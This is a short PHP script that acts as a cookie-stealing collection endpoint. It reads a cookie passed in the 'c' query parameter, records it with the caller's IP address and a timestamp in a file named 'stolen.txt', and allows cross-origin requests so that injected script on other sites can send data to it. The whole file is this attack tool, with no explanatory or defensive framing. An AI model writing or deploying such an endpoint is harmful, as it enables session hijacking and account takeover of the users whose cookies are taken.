
<?php
header("Access-Control-Allow-Origin:*");

if(isset($_GET['c'])){
    $cookie = $_GET['c'];
    $time = date("Y-M-D H:i:s");
    $adders = $_SERVER['REMOTE_ADDR'];

    $log = "[$time] | IP:$adders | COOKIE:$cookie \n";
    file_put_contents(__DIR__."/stolen.txt",$log,FILE_APPEND);
    http_response_code(200);
}
?>